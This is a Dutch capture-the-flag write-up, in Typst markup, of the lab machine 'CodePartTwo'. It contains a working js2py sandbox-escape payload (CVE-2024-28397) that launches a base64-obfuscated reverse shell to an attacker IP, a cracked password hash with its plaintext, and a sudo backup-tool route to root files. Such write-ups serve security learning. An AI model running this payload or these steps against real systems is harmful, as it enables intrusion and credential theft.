#import "/template.typ": article

#document(
  "/writeups/code-part-two.html",
  title: "CodePartTwo",
  date: datetime(year: 2025, month: 1, day: 30),
  keywords: ("linux", "easy"),
)[
  #show: article

  Er draait niks op poort 80 maar na een snelle nmap zie ik een server op poort
  8000\. Zo te zien draait hier een code sandbox voor JavaScript code geschreven
  in Python.

  Nu is de code van deze server open-source beschikbaar en het downloaden
  hiervan toont dat er een Python library gebruikt wordt die vatbaar is. Het
  gaat dan om #link(
    "https://github.com/Marven11/CVE-2024-28397-js2py-Sandbox-Escape/blob/main/analysis_en.md",
  )[CVE-2024-28397]. Hiermee is een sandbox escape mogelijk!

  Na testen zie ik niet alle data terugkomen, er gaat iets mis met serialiseren
  maar met een `curl` command uitvoeren en er komt een request binnen. Hier heb
  ik dus RCE!

  Met de volgende payload krijg ik een revshell:

  ```js
  let cmd = 'bash -c "$(echo -n YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNi4xMi85MDAxIDA+JjE= | base64 -d)"'

  let a = Object.getOwnPropertyNames({}).__class__.__base__.__getattribute__
  let obj = a(a(a,"__class__"), "__base__")
  function findpopen(o) {
      let result;
      for(let i in o.__subclasses__()) {
          let item = o.__subclasses__()[i]
          if(item.__module__ == "subprocess" && item.__name__ == "Popen") {
              return item
          }
          if(item.__name__ != "type" && (result = findpopen(item))) {
              return result
          }
      }
  }
  let result = findpopen(obj)(cmd, -1, null, -1, -1, -1, null, null, true).communicate()
  ```

  = De DB

  Op de server staat een database met daarin een user table met password hashes.
  Deze lokaal proberen te kraken levert het volgede op:

  ```
  marco:649c9d65a206a75f5abe509fe128bce5:sweetangelbabylove
  ```

  Deze credentials werken ook voor SSH toegang.

  = Privesc

  Marco mag met sudo `npbackup-cli` draaien. Het is relatief makkelijk om de
  root folder mee te nemen in de backup die daarna met `--dump` uitgelezen kan
  worden. Hiermee heb ik de root flag te pakken.
]
